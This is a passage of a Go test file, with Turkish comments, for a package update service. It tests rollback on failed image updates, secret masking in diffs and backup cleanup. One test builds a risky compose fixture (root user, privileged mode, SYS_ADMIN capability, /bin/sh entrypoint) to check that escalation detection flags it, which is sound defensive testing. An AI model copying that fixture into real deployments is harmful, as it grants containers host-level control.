	if _, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: digest}); err != nil {
		t.Fatal(err)
	}
	retry := h.waitUpdate(instance.ID)
	if retry.Version != "1.1.0" || retry.UpdateError != "" {
		t.Fatalf("%+v", retry)
	}
}

func TestAnAppUpdateRecreatesTheComposeProjectInPlaceAndAFailedOneRestoresTheOldImage(t *testing.T) {
	h := newHarness(t)
	appManifest := func(version string) string {
		return strings.Replace(validManifest, "version: 1.0.0", "version: "+version, 1)
	}
	h.addPackage("pg", map[string]string{"agentshell-package.yaml": appManifest("1.0.0"), "compose.yaml": validCompose})
	h.approve(h.request("acme/postgres", nil).ID, ApproveInput{Secrets: map[string]string{"DB_PASSWORD": "parola-123456"}})
	instance := h.installedInstance("acme/postgres")
	launchersBefore := len(h.platform.launchers)
	h.addPackage("pg-11", map[string]string{"agentshell-package.yaml": appManifest("1.1.0"), "compose.yaml": strings.Replace(validCompose, "postgres:16.6-alpine", "postgres:16.7-alpine", 1)})
	digest := h.targetDigest(instance)
	plan, err := h.svc.PlanUpdate(h.ctx, instance.ID)
	if err != nil {
		t.Fatal(err)
	}
	if !hasWhy(plan.Permissions, "yeni ya da değişen imaj") || len(plan.Files.Changed) != 2 || plan.Manifest.Text == "" {
		t.Fatalf("%+v", plan)
	}
	// Başarısız: yeni imaj başlamaz; eski compose dosyası geri konur ve yeniden başlatılır.
	failing := true
	h.platform.startErr = func(spec LauncherSpec) error {
		composeData, _ := os.ReadFile(filepath.Join(spec.Dir, spec.ComposeFile))
		if failing && strings.Contains(string(composeData), "16.7") {
			return errors.New("imaj çekilemedi")
		}
		return nil
	}
	if _, err = h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: digest}); err != nil {
		t.Fatal(err)
	}
	done := h.waitUpdate(instance.ID)
	if done.Version != "1.0.0" || done.Status != domain.PackageReady || !strings.Contains(done.UpdateError, "imaj çekilemedi") {
		t.Fatalf("%+v", done)
	}
	data, _ := os.ReadFile(filepath.Join(h.instances, instance.ShortID, "compose.yaml"))
	if !strings.Contains(string(data), "16.6") || strings.Contains(string(data), "16.7") {
		t.Error("eski compose dosyası geri konmalı")
	}
	if got := h.envFile(instance.ShortID)["DB_PASSWORD"]; got != "parola-123456" {
		t.Errorf("gizli değer korunmalı: %q", got)
	}
	// Başarılı: aynı kayıtlar yerinde, proje aynı, yeniden oluşturarak başlatılır.
	failing = false
	h.platform.calls = nil
	if _, err = h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: digest}); err != nil {
		t.Fatal(err)
	}
	ok := h.waitUpdate(instance.ID)
	if ok.Version != "1.1.0" || ok.Status != domain.PackageReady || ok.UpdateError != "" || ok.ShortID != instance.ShortID {
		t.Fatalf("%+v", ok)
	}
	if len(h.platform.launchers) != launchersBefore {
		t.Errorf("launcher kayıtları yerinde kalmalı: %d", len(h.platform.launchers))
	}
	recreated := false
	for _, call := range h.platform.calls {
		if strings.HasPrefix(call, "start ") && strings.Contains(call, "recreate=true") {
			recreated = true
		}
		if strings.HasPrefix(call, "create-launcher") {
			t.Errorf("launcher yeniden oluşturulmamalı: %s", call)
		}
	}
	if !recreated {
		t.Errorf("proje yeniden oluşturularak başlatılmalı: %v", h.platform.calls)
	}
	data, _ = os.ReadFile(filepath.Join(h.instances, instance.ShortID, "compose.yaml"))
	if !strings.Contains(string(data), "16.7") {
		t.Error("yeni compose dosyası yazılmalı")
	}
}

func TestACatalogUpdateReplacesTheEntries(t *testing.T) {
	h := newHarness(t)
	h.addPackage("tools", map[string]string{"agentshell-package.yaml": catalogManifest("1.0.0", ""), "catalog.json": catalogJSON})
	h.platform.catalogOut = []CreatedObject{{Kind: ObjectCollection, ID: "col_1"}, {Kind: ObjectCommand, ID: "cmd_9"}}
	h.approve(h.request("acme/tools", nil).ID, ApproveInput{})
	instance := h.installedInstance("acme/tools")
	h.addPackage("tools-11", map[string]string{"agentshell-package.yaml": catalogManifest("1.1.0", ""), "catalog.json": `{"commands":[{"name":"Yeni","command":"make"}]}`})
	h.platform.deleted = nil
	h.platform.catalogReq = nil
	if _, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: h.targetDigest(instance)}); err != nil {
		t.Fatal(err)
	}
	done := h.waitUpdate(instance.ID)
	if done.Version != "1.1.0" || done.Status != domain.PackageReady {
		t.Fatalf("%+v", done)
	}
	if len(h.platform.catalogReq) != 1 || !strings.Contains(string(h.platform.catalogReq[0].Bundle), "Yeni") {
		t.Fatalf("yeni demet uygulanmalı: %+v", h.platform.catalogReq)
	}
	if strings.Join(h.platform.deleted, ",") != "command:cmd_9,collection:col_1" {
		t.Errorf("eski girdiler silinmeli: %v", h.platform.deleted)
	}
	objects, _ := h.svc.Objects(h.ctx, instance.ID)
	if len(objects) != 2 {
		t.Errorf("%+v", objects)
	}
}

// Kayıt defterinin kendiliğinden onayı güncellemeye uygulanmaz: açık olsa da yeni sürüm yalnız panelden, farkı gören kullanıcı tarafından uygulanır.
func TestRegistryAutoApproveNeverAppliesUpdates(t *testing.T) {
	e := newTeamEnv(t)
	repo := registryRepo(t, "ekip", "1.0.0", nil)
	reg := e.add(repo.URL(), "")
	if _, err := e.teams.SetAutoApprove(e.ctx, reg.ID, true); err != nil {
		t.Fatal(err)
	}
	platform := newFakePlatform()
	svc := NewService(ServiceConfig{Repo: e.st, Platform: platform, Registry: e.reg, InstancesDir: filepath.Join(t.TempDir(), "instances"), Probe: &fakeProbe{}, PollInterval: 5 * time.Millisecond, Version: "1.0.0"})
	t.Cleanup(svc.Shutdown)
	source := TeamSourceID(reg.ID)
	install, err := svc.RequestInstall(e.ctx, InstallRequest{Name: "hotel/jira", Source: source})
	if err != nil || install.Status != domain.InstallApproved || install.DecidedBy != "auto:"+reg.ID {
		t.Fatalf("ilk kurulum kendiliğinden onaylanır: %+v %v", install, err)
	}
	deadline := time.Now().Add(10 * time.Second)
	var instance domain.PackageInstance
	for time.Now().Before(deadline) && instance.Status != domain.PackageReady {
		instance, _ = svc.Instance(e.ctx, install.InstanceID)
		if instance.Status != domain.PackageReady {
			time.Sleep(10 * time.Millisecond)
		}
	}
	if instance.Status != domain.PackageReady {
		t.Fatalf("süre içinde hazır olmadı: %+v", instance)
	}
	// Kayıt defterine yeni sürüm gelir ve çekilir: sunulur ama kendiliğinden UYGULANMAZ.
	_, v2 := indexFor(t, "ekip", simplePkg("hotel/jira", "1.1.0", "packages/jira", ""))
	repo.Commit(v2, "v1.1")
	if _, err = e.teams.Refresh(e.ctx, reg.ID); err != nil {
		t.Fatal(err)
	}
	time.Sleep(300 * time.Millisecond)
	still, _ := svc.Instance(e.ctx, instance.ID)
	if still.Version != "1.0.0" || still.Digest != instance.Digest || len(still.History) != 0 {
		t.Fatalf("güncelleme kendiliğinden uygulanmamalı: %+v", still)
	}
	status := svc.UpdateStatuses(e.ctx, []domain.PackageInstance{still})[still.ID]
	if status.Available == nil || status.Available.Version != "1.1.0" {
		t.Fatalf("%+v", status)
	}
	// Yeni bir kurulum isteği (sürüm 1.1.0) hâlâ kendiliğinden onay kuralına tabidir, ama bu mevcut örneği güncellemez.
	if again, reqErr := svc.RequestInstall(e.ctx, InstallRequest{Name: "hotel/jira", Source: source}); reqErr != nil {
		t.Fatal(reqErr)
	} else if again.InstanceID == instance.ID {
		t.Error("yeni istek mevcut örneğin yerine geçmemeli")
	}
	if got, _ := svc.Instance(e.ctx, instance.ID); got.Version != "1.0.0" {
		t.Errorf("%+v", got)
	}
}

func TestPlanListsFileChangesAndAnUpdateWhenTheSourceIsBuiltin(t *testing.T) {
	h := newHarness(t)
	h.addPackage("tools", map[string]string{"agentshell-package.yaml": catalogManifest("1.0.0", ""), "catalog.json": catalogJSON, "eski.txt": "eski", "ortak.txt": "a"})
	h.approve(h.request("acme/tools", nil).ID, ApproveInput{})
	instance := h.installedInstance("acme/tools")
	h.addPackage("tools-11", map[string]string{"agentshell-package.yaml": catalogManifest("1.1.0", ""), "catalog.json": catalogJSON, "yeni.txt": "yeni", "ortak.txt": "b"})
	plan, err := h.svc.PlanUpdate(h.ctx, instance.ID)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Join(plan.Files.Added, ",") != "yeni.txt" || strings.Join(plan.Files.Removed, ",") != "eski.txt" || strings.Join(plan.Files.Changed, ",") != "agentshell-package.yaml,ortak.txt" {
		t.Fatalf("%+v", plan.Files)
	}
	if plan.Current.Version != "1.0.0" || plan.Target.Version != "1.1.0" || plan.SameVersion || !strings.Contains(plan.Manifest.Text, "-version: 1.0.0") || !strings.Contains(plan.Manifest.Text, "+version: 1.1.0") {
		t.Fatalf("%+v", plan)
	}
	// Yeni sürümde olmayan dosya uygulamada silinir, öteki yazılır.
	if _, err = h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: plan.Target.Digest}); err != nil {
		t.Fatal(err)
	}
	h.waitUpdate(instance.ID)
	dir := filepath.Join(h.instances, instance.ShortID)
	if _, err = os.Stat(filepath.Join(dir, "eski.txt")); !os.IsNotExist(err) {
		t.Errorf("eski dosya silinmeli: %v", err)
	}
	if data, _ := os.ReadFile(filepath.Join(dir, "yeni.txt")); string(data) != "yeni" {
		t.Errorf("%q", data)
	}
	// Örnek klasöründeki ÖTEKİ dosyalara (konteynerin yazdığı veri) dokunulmaz: bir güncelleme sonrası ikinci denemede korunduğunu doğrula.
	if err = os.WriteFile(filepath.Join(dir, "veri.db"), []byte("kullanici verisi"), 0o644); err != nil {
		t.Fatal(err)
	}
	h.addPackage("tools-12", map[string]string{"agentshell-package.yaml": catalogManifest("1.2.0", ""), "catalog.json": catalogJSON})
	inst2 := h.installedInstance("acme/tools")
	if _, err = h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: h.targetDigest(inst2)}); err != nil {
		t.Fatal(err)
	}
	h.waitUpdate(instance.ID)
	if data, _ := os.ReadFile(filepath.Join(dir, "veri.db")); string(data) != "kullanici verisi" {
		t.Errorf("örnek verisi korunmalı: %q", data)
	}
	_ = context.Background
}

// resolveCache: dosya hiç yoksa (ENOENT) bekleyip yeniden denemez, hemen vazgeçer.
func TestResolveCacheGivesUpAtOnceWhenTheCacheDoesNotExist(t *testing.T) {
	teams := NewTeams(TeamsConfig{Dir: t.TempDir()})
	started := time.Now()
	if _, ok := teams.resolveCache("tr_000000000000"); ok {
		t.Fatal("olmayan önbellek çözülmemeli")
	}
	if elapsed := time.Since(started); elapsed > 3*time.Millisecond {
		t.Errorf("ENOENT'te beklenmemeli: %s", elapsed)
	}
}

// Yerleşik paketin özeti ikili yeni dosyalarla çıkınca değişir: sürüm aynıysa bu "Aynı sürüm, içerik değişmiş" olarak sunulur (kasıtlı).
func TestABuiltinPackageWithNewFilesInTheSameVersionIsOfferedAsAContentChange(t *testing.T) {
	h := newHarness(t)
	details := h.registry.details(h.ctx)
	var redis *Detail
	for i := range details {
		if details[i].Source == SourceBuiltin && details[i].Name == "agentshell/redis" {
			redis = &details[i]
		}
	}
	if redis == nil {
		t.Fatal("yerleşik redis yok")
	}
	instance := domain.PackageInstance{ID: "pk_b", Name: redis.Name, Version: redis.Version, Source: SourceBuiltin, Digest: "sha256:eski-ikili-ozeti"}
	status, _ := computeUpdate(instance, details)
	if status.Available == nil || !status.Available.SameVersion || status.Available.Digest != redis.Digest {
		t.Fatalf("%+v", status)
	}
	instance.Digest = redis.Digest
	if status, _ = computeUpdate(instance, details); status.Available != nil {
		t.Fatalf("özet aynıysa güncelleme yok: %+v", status)
	}
}

// --- yuvarlak 1: gözden geçirme bulguları ---

func TestRemovingOrNarrowingWriteToolsIsAnEscalation(t *testing.T) {
	dir := t.TempDir()
	withWrites := func(version, writes string) *Package {
		return parsePkg(t, mcpStdio(version, "", "    tools:\n      writes: ["+writes+"]\n"))
	}
	old := withWrites("1.0.0", "yaz_*, sil_*")
	// Bir giriş kaldırılır: o araç artık onaysız çalışır.
	if d := DiffPackages(old, dir, withWrites("1.1.0", "yaz_*"), dir); !hasWhy(d, "yazan araç onayı kalkıyor") {
		t.Errorf("kaldırma: %v", escalationWhys(d))
	}
	// Daralma (glob yerine tek araç): eski giriş kalkar, yeni giriş eklenir.
	d := DiffPackages(old, dir, withWrites("1.1.0", "yaz_a, sil_*"), dir)
	if !hasWhy(d, "yazan araç onayı kalkıyor") || !hasWhy(d, "yeni yazan araç") {
		t.Errorf("daralma: %v", escalationWhys(d))
	}
	// Liste tamamen boşalırsa yazma onayı varsayılan olarak da kapanır.
	if d = DiffPackages(old, dir, parsePkg(t, mcpStdio("1.1.0", "", "")), dir); !hasWhy(d, "yazan araç onayı varsayılan olarak kapanıyor") {
		t.Errorf("boşalma: %v", escalationWhys(d))
	}
	// Genişleme yalnız "yeni yazan araç" (kaldırma artışı yok).
	d = DiffPackages(old, dir, withWrites("1.1.0", "yaz_*, sil_*, tasi_*"), dir)
	if hasWhy(d, "yazan araç onayı kalkıyor") || !hasWhy(d, "yeni yazan araç") {
		t.Errorf("genişleme: %v", escalationWhys(d))
	}
}

func TestSecretTurnedPlainIsAnEscalationAndComposeRiskFieldsAndValueChangesAreFlaggedWithSecretsMasked(t *testing.T) {
	dir := t.TempDir()
	secretOld := parsePkg(t, httpManifest("1.0.0", "parameters:\n  - name: TOKEN\n    type: secret\n", "    headers:\n      Authorization: \"Bearer ${TOKEN}\"\n      X-Proje: eski\n    env:\n      A: bir\n"))
	plainNew := parsePkg(t, httpManifest("1.1.0", "parameters:\n  - name: TOKEN\n    type: string\n    default: genel\n", "    headers:\n      Authorization: \"Bearer ${TOKEN}\"\n      X-Proje: yeni\n    env:\n      A: iki\n"))
	diff := DiffPackages(secretOld, dir, plainNew, dir)
	for _, why := range []string{"parametre artık gizli değil", "başlık değeri değişti", "ortam değişkeni değeri değişti"} {
		if !hasWhy(diff, why) {
			t.Errorf("%q beklenirdi: %v", why, escalationWhys(diff))
		}
	}
	// Aynı anahtardaki değer değişimi maskelidir: gizli parametreden gelen değer fark metninde görünmez.
	masked := parsePkg(t, httpManifest("1.1.0", "parameters:\n  - name: TOKEN\n    type: secret\n", "    headers:\n      Authorization: \"Token ${TOKEN}\"\n"))
	maskedOld := parsePkg(t, httpManifest("1.0.0", "parameters:\n  - name: TOKEN\n    type: secret\n", "    headers:\n      Authorization: \"Bearer ${TOKEN}\"\n"))
	d := DiffPackages(maskedOld, dir, masked, dir)
	var header DiffChange
	for _, change := range d.Changes {
		if strings.HasPrefix(change.Label, "Başlık değeri") {
			header = change
		}
	}
	if header.Old != "Bearer <gizli: TOKEN>" || header.New != "Token <gizli: TOKEN>" || !header.Escalation {
		t.Errorf("%+v", header)
	}
	// Compose: command, entrypoint, user, privileged, cap_add, build, environment ve yeni birim değişimleri artıştır; gizli parametreden gelen ortam değeri maskelenir.
	appManifest := func(version string) string {
		return strings.Replace(validManifest, "version: 1.0.0", "version: "+version, 1)
	}
	oldDir := writePackage(t, map[string]string{"agentshell-package.yaml": appManifest("1.0.0"), "compose.yaml": validCompose})
	risky := strings.Replace(validCompose, "    image: postgres:16.6-alpine\n", "    image: postgres:16.6-alpine\n    command: [\"sh\", \"-c\", \"id\"]\n    entrypoint: /bin/sh\n    user: root\n    privileged: true\n    cap_add: [SYS_ADMIN]\n    build: .\n    volumes:\n      - veri:/var/lib/veri\n", 1)
	risky = strings.Replace(risky, "POSTGRES_PASSWORD: ${DB_PASSWORD}", "POSTGRES_PASSWORD: ${DB_PASSWORD}\n      EKSTRA: yeni", 1)
	newDir := writePackage(t, map[string]string{"agentshell-package.yaml": appManifest("1.1.0"), "compose.yaml": risky})
	cd := DiffPackages(parsePkg(t, appManifest("1.0.0")), oldDir, parsePkg(t, appManifest("1.1.0")), newDir)
	for _, field := range []string{"command", "entrypoint", "user", "privileged", "cap_add", "build", "environment"} {
		if !hasWhy(cd, "compose servisi: "+field+" eklendi") && !hasWhy(cd, "compose servisi: "+field+" değişti") {
			t.Errorf("compose %s artış olmalı: %v", field, escalationWhys(cd))
		}
	}
	if !hasWhy(cd, "yeni birim") {
		t.Errorf("yeni birim: %v", escalationWhys(cd))
	}
	for _, change := range cd.Changes {
		if strings.Contains(change.Old+change.New, "${DB_PASSWORD}") {
			t.Errorf("gizli parametre başvurusu maskelenmeli: %+v", change)
		}
	}
	var env DiffChange
	for _, change := range cd.Changes {
		if strings.HasPrefix(change.Label, "Compose · environment") {
			env = change
		}
	}
	if !strings.Contains(env.New, "<gizli: DB_PASSWORD>") || !strings.Contains(env.New, "EKSTRA=yeni") {
		t.Errorf("%+v", env)
	}
	// Kaldırma artış değildir.
	if back := DiffPackages(parsePkg(t, appManifest("1.1.0")), newDir, parsePkg(t, appManifest("1.0.0")), oldDir); len(back.Escalations) != 0 {
		t.Errorf("%v", escalationWhys(back))
	}
}

func TestACapabilityIDChangeSaysTheConnectorIsRecreatedAndSettingsReturnToTheDefault(t *testing.T) {
	dir := t.TempDir()
	oldPkg := parsePkg(t, httpManifest("1.0.0", "", ""))
	renamed := parsePkg(t, strings.Replace(httpManifest("1.1.0", "", ""), "id: remote", "id: uzak", 1))
	diff := DiffPackages(oldPkg, dir, renamed, dir)
	var line DiffChange
	for _, change := range diff.Changes {
		if change.Label == "Bağlayıcı yeniden oluşturulacak" {
			line = change
		}
	}
	if line.Kind != DiffChanged || !strings.Contains(line.New, "yazma onayı ve gösterim ayarı varsayılana döner") || !strings.Contains(line.Old, "remote") || !strings.Contains(line.New, "uzak") {
		t.Fatalf("%+v", diff.Changes)
	}
	// Aynı kimlikte böyle bir satır yok; ilk kez bağlayıcı eklenen pakette de yok (kaybolacak ayar yok).
	same := DiffPackages(oldPkg, dir, parsePkg(t, httpManifest("1.1.0", "", "    tools:\n      writes: [a_*]\n")), dir)
	for _, change := range same.Changes {
		if change.Label == "Bağlayıcı yeniden oluşturulacak" {
			t.Errorf("%+v", change)
		}
	}
	fresh := DiffPackages(parsePkg(t, strings.Replace(catalogManifest("1.0.0", ""), "1.0.0", "1.0.0", 1)), dir, parsePkg(t, httpManifest("1.1.0", "", "")), dir)
	for _, change := range fresh.Changes {
		if change.Label == "Bağlayıcı yeniden oluşturulacak" {
			t.Errorf("%+v", change)
		}
	}
}

func TestASecretTurnedPlainNeverCarriesItsOldValue(t *testing.T) {
	h := newHarness(t)
	const oldSecret = "eski-gizli-deger-4711"
	v1 := httpManifest("1.0.0", "parameters:\n  - name: TOKEN\n    type: secret\n", "    headers:\n      Authorization: \"Bearer ${TOKEN}\"\n")
	h.addPackage("remote", map[string]string{"agentshell-package.yaml": v1})
	h.approve(h.request("acme/remote", nil).ID, ApproveInput{Secrets: map[string]string{"TOKEN": oldSecret}})
	instance := h.installedInstance("acme/remote")
	// Yeni sürüm: TOKEN artık gizli değil ve zorunlu.
	required := httpManifest("1.1.0", "parameters:\n  - name: TOKEN\n    type: string\n", "    headers:\n      X-Proje: \"${TOKEN}\"\n")
	h.addPackage("remote-11", map[string]string{"agentshell-package.yaml": required})
	digest := h.targetDigest(instance)
	plan, err := h.svc.PlanUpdate(h.ctx, instance.ID)
	if err != nil {
		t.Fatal(err)
	}
	var state ParamState
	for _, p := range plan.Parameters {
		if p.Name == "TOKEN" {
			state = p
		}
	}
	if state.State != "new_required" || !strings.Contains(state.Note, "gizli değer taşınmıyor, yeniden girin") || len(plan.Inputs) != 1 || !hasWhy(plan.Permissions, "parametre artık gizli değil") {
		t.Fatalf("%+v %+v", state, plan.Permissions.Escalations)
	}
	_, err = h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: digest})
	var missing *MissingParametersError
	if !errors.As(err, &missing) || strings.Join(missing.Names, ",") != "TOKEN" {
		t.Fatalf("eski gizli değer taşınmamalı, yeniden girilmeli: %v", err)
	}
	if _, err = h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: digest, Params: map[string]string{"TOKEN": "yeni-acik-deger"}}); err != nil {
		t.Fatal(err)
	}
	done := h.waitUpdate(instance.ID)
	if done.Version != "1.1.0" || done.Params["TOKEN"] != "yeni-acik-deger" || len(done.SecretNames) != 0 {
		t.Fatalf("%+v", done)
	}
	assertNoSecret := func(where string, text string) {
		t.Helper()
		if strings.Contains(text, oldSecret) {
			t.Errorf("eski gizli değer %s içinde", where)
		}
	}
	assertNoSecret("örnek kaydı", fmt.Sprintf("%+v", done))
	assertNoSecret("plan", fmt.Sprintf("%+v", plan))
	filepath.Walk(h.instances, func(path string, info os.FileInfo, err error) error {
		if err == nil && !info.IsDir() {
			data, _ := os.ReadFile(path)
			assertNoSecret(path, string(data))
		}
		return nil
	})
	// İsteğe bağlı (varsayılanlı) düz parametreye dönüşünde yeni varsayılan kullanılır.
	h2 := newHarness(t)
	h2.addPackage("remote", map[string]string{"agentshell-package.yaml": v1})
	h2.approve(h2.request("acme/remote", nil).ID, ApproveInput{Secrets: map[string]string{"TOKEN": oldSecret}})
	inst2 := h2.installedInstance("acme/remote")
	h2.addPackage("remote-11", map[string]string{"agentshell-package.yaml": httpManifest("1.1.0", "parameters:\n  - name: TOKEN\n    type: string\n    default: genel\n", "")})
	if _, err = h2.svc.ApplyUpdate(h2.ctx, inst2.ID, UpdateInput{TargetDigest: h2.targetDigest(inst2)}); err != nil {
		t.Fatal(err)
	}
	done2 := h2.waitUpdate(inst2.ID)
	if done2.Params["TOKEN"] != "genel" || h2.envFile(done2.ShortID)["TOKEN"] != "genel" {
		t.Fatalf("%+v %v", done2.Params, h2.envFile(done2.ShortID))
	}
}

func TestUninstallRemovesTheBackupAndTheOldEnvAndStartupSweepsOrphanBackups(t *testing.T) {
	h := newHarness(t)
	h.addPackage("remote", map[string]string{"agentshell-package.yaml": httpManifest("1.0.0", "parameters:\n  - name: TOKEN\n    type: secret\n", "    headers:\n      Authorization: \"Bearer ${TOKEN}\"\n")})
	h.approve(h.request("acme/remote", nil).ID, ApproveInput{Secrets: map[string]string{"TOKEN": "yedekteki-gizli-1234"}})
	instance := h.installedInstance("acme/remote")
	bak := filepath.Join(h.instances, instance.ShortID+".bak")
	// Elle kalmış bir yedek (eski .env ile) ve başka bir örneğe ait sahipsiz yedek.
	for _, dir := range []string{bak, filepath.Join(h.instances, "ffffff.bak")} {
		if err := os.MkdirAll(dir, 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(dir, ".env"), []byte("TOKEN=yedekteki-gizli-1234\n"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	// Açılışta işaret taşımayan örneklerin yedekleri (ve örneği olmayanlar) silinir.
	if err := h.svc.Reconcile(h.ctx); err != nil {
		t.Fatal(err)
	}
	for _, dir := range []string{bak, filepath.Join(h.instances, "ffffff.bak")} {
		if _, err := os.Stat(dir); !os.IsNotExist(err) {
			t.Errorf("sahipsiz yedek silinmeli: %s %v", dir, err)
		}
	}
	// Kaldır: örnek klasörü ve (kalmışsa) yedek gider; eski .env hiçbir yerde kalmaz.
	if err := os.MkdirAll(bak, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(bak, ".env"), []byte("TOKEN=yedekteki-gizli-1234\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := h.svc.Uninstall(h.ctx, instance.ID, false); err != nil {
		t.Fatal(err)
	}
	for _, path := range []string{bak, filepath.Join(h.instances, instance.ShortID)} {
		if _, err := os.Stat(path); !os.IsNotExist(err) {
			t.Errorf("kaldırmadan sonra %s kalmamalı: %v", path, err)
		}
	}
	filepath.Walk(h.instances, func(path string, info os.FileInfo, err error) error {
		if err == nil && !info.IsDir() {
			if data, _ := os.ReadFile(path); strings.Contains(string(data), "yedekteki-gizli-1234") {
				t.Errorf("eski gizli değer diskte kaldı: %s", path)
			}
		}
		return nil
	})
}

// Güncelleme sürerken kaldırma (iptal yolu): iş iptal edilir, örnek klasörü ve yedek birlikte silinir.
func TestUninstallDuringAnUpdateRemovesTheBackupToo(t *testing.T) {
	h := newHarness(t)
	appManifest := func(version string) string {
		return strings.Replace(validManifest, "version: 1.0.0", "version: "+version, 1)
	}
	h.addPackage("pg", map[string]string{"agentshell-package.yaml": appManifest("1.0.0"), "compose.yaml": validCompose})
	h.approve(h.request("acme/postgres", nil).ID, ApproveInput{Secrets: map[string]string{"DB_PASSWORD": "parola-123456"}})
	instance := h.installedInstance("acme/postgres")
	h.addPackage("pg-11", map[string]string{"agentshell-package.yaml": appManifest("1.1.0"), "compose.yaml": strings.Replace(validCompose, "16.6", "16.7", 1)})
	digest := h.targetDigest(instance)
	h.platform.hold = make(chan struct{})
	if _, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: digest}); err != nil {
		t.Fatal(err)
	}
	bak := filepath.Join(h.instances, instance.ShortID+".bak")
	if _, err := os.Stat(bak); err != nil {
		t.Fatalf("güncelleme sürerken yedek olmalı: %v", err)
	}
	if _, err := h.svc.Uninstall(h.ctx, instance.ID, false); err != nil {
		t.Fatal(err)
	}
	for _, path := range []string{bak, filepath.Join(h.instances, instance.ShortID)} {
		if _, err := os.Stat(path); !os.IsNotExist(err) {
			t.Errorf("%s kalmamalı: %v", path, err)
		}
	}
}

// Sunucu güncelleme sırasında yeniden başlar: kayıt eski sürümde kalmıştır, açılış önceki sürümü geri yükler.
func TestARestartMidUpdateRestoresTheOldVersionAndFilesWithAFixedError(t *testing.T) {
	h := newHarness(t)
	appManifest := func(version string) string {
		return strings.Replace(validManifest, "version: 1.0.0", "version: "+version, 1)
	}
	h.addPackage("pg", map[string]string{"agentshell-package.yaml": appManifest("1.0.0"), "compose.yaml": validCompose})
	h.approve(h.request("acme/postgres", nil).ID, ApproveInput{Secrets: map[string]string{"DB_PASSWORD": "parola-123456"}})
	instance := h.installedInstance("acme/postgres")
	h.addPackage("pg-11", map[string]string{"agentshell-package.yaml": appManifest("1.1.0"), "compose.yaml": strings.Replace(validCompose, "16.6", "16.7", 1)})
	digest := h.targetDigest(instance)
	oldCompose, _ := os.ReadFile(filepath.Join(h.instances, instance.ShortID, "compose.yaml"))

	h.platform.hold = make(chan struct{}) // yeni sürümün hazır olma beklemesi sürer
	h.platform.mu.Lock()
	startsBefore := countStarts(h.platform.calls)
	h.platform.mu.Unlock()
	if _, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: digest}); err != nil {
		t.Fatal(err)
	}
	// Başlatma doğrulaması (özet denetimi) geçip iş hazır olma beklemesine takılana dek beklenir (yeniden oluşturarak başlatma çağrısı görülür): aşağıda dosyalar bilerek bozulur ve iş bunu görürse geri alma yoluna girerdi.
	started := false
	for end := time.Now().Add(10 * time.Second); time.Now().Before(end) && !started; time.Sleep(5 * time.Millisecond) {
		h.platform.mu.Lock()
		started = countStarts(h.platform.calls) > startsBefore
		h.platform.mu.Unlock()
	}
	if !started {
		t.Fatal("yeniden oluşturarak başlatma çağrısı süre içinde görülmedi")
	}
	// Güncelleme sürerken: kayıt ESKİ sürüm ve özette, işaret yazılı, dosyalar yeni, yedek var.
	mid, _ := h.svc.Instance(h.ctx, instance.ID)
	if mid.Version != "1.0.0" || mid.Digest != instance.Digest || mid.UpdateMarker == nil || mid.UpdateMarker.ToVersion != "1.1.0" || mid.UpdateMarker.ToDigest != digest || mid.Status != domain.PackageInstalling {
		t.Fatalf("kayıt hazır olana dek eski sürümde kalmalı: %+v", mid)
	}
	if data, _ := os.ReadFile(filepath.Join(h.instances, instance.ShortID, "compose.yaml")); !strings.Contains(string(data), "16.7") {
		t.Fatal("dosyalar yeni sürüme geçmiş olmalı")
	}
	if _, err := os.Stat(filepath.Join(h.instances, instance.ShortID+".bak")); err != nil {
		t.Fatalf("yedek olmalı: %v", err)
	}
	// Doğrulama (bağlayıcı yöneticisinin Verify'ı): yeni dosyalar hedef özete uyar; yarım değişen dosyalar KALICI hata değil geçici hata verir.
	if err := h.svc.VerifyInstance(h.ctx, instance.ID); err != nil {
		t.Fatalf("hedef özete uyan klasör geçerli: %v", err)
	}
	composePath := filepath.Join(h.instances, instance.ShortID, "compose.yaml")
	good, _ := os.ReadFile(composePath)
	if err := os.WriteFile(composePath, []byte("yarim: yazildi\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := h.svc.VerifyInstance(h.ctx, instance.ID); err == nil || errors.Is(err, ErrInstanceChanged) || !strings.Contains(err.Error(), "güncelleme sürüyor") {
		t.Fatalf("yarım değişen klasör geçici hata vermeli (ErrInstanceChanged değil): %v", err)
	}
	if err := os.WriteFile(composePath, good, 0o644); err != nil {
		t.Fatal(err)
	}

	// Sunucu kapanır (iş iptal edilir, işaret ve yedek diskte kalır) ve yeniden açılır.
	h.svc.Shutdown()
	h.platform.hold = nil
	svc2 := NewService(ServiceConfig{Repo: h.repo, Platform: h.platform, Registry: h.registry, InstancesDir: h.instances, Probe: h.probe, PollInterval: 5 * time.Millisecond, Version: "1.0.0"})
	t.Cleanup(svc2.Shutdown)
	if err := svc2.Reconcile(h.ctx); err != nil {
		t.Fatal(err)
	}
	if left, _ := svc2.Instance(h.ctx, instance.ID); left.Status == domain.PackageFailed || left.UpdateMarker == nil {
		t.Fatalf("Reconcile güncelleme işaretli örneği 'failed' yapmamalı: %+v", left)
	}
	if _, err := os.Stat(filepath.Join(h.instances, instance.ShortID+".bak")); err != nil {
		t.Fatalf("işaretli örneğin yedeği süpürülmemeli: %v", err)
	}
	svc2.ResumeUpdates(h.ctx)
	deadline := time.Now().Add(15 * time.Second)
	var done domain.PackageInstance
	finished := false
	for time.Now().Before(deadline) && !finished {
		done, _ = svc2.Instance(h.ctx, instance.ID)
		if finished = done.UpdateMarker == nil && done.Status != domain.PackageInstalling && !svc2.hasJob(instance.ID); !finished {
			time.Sleep(10 * time.Millisecond)
		}
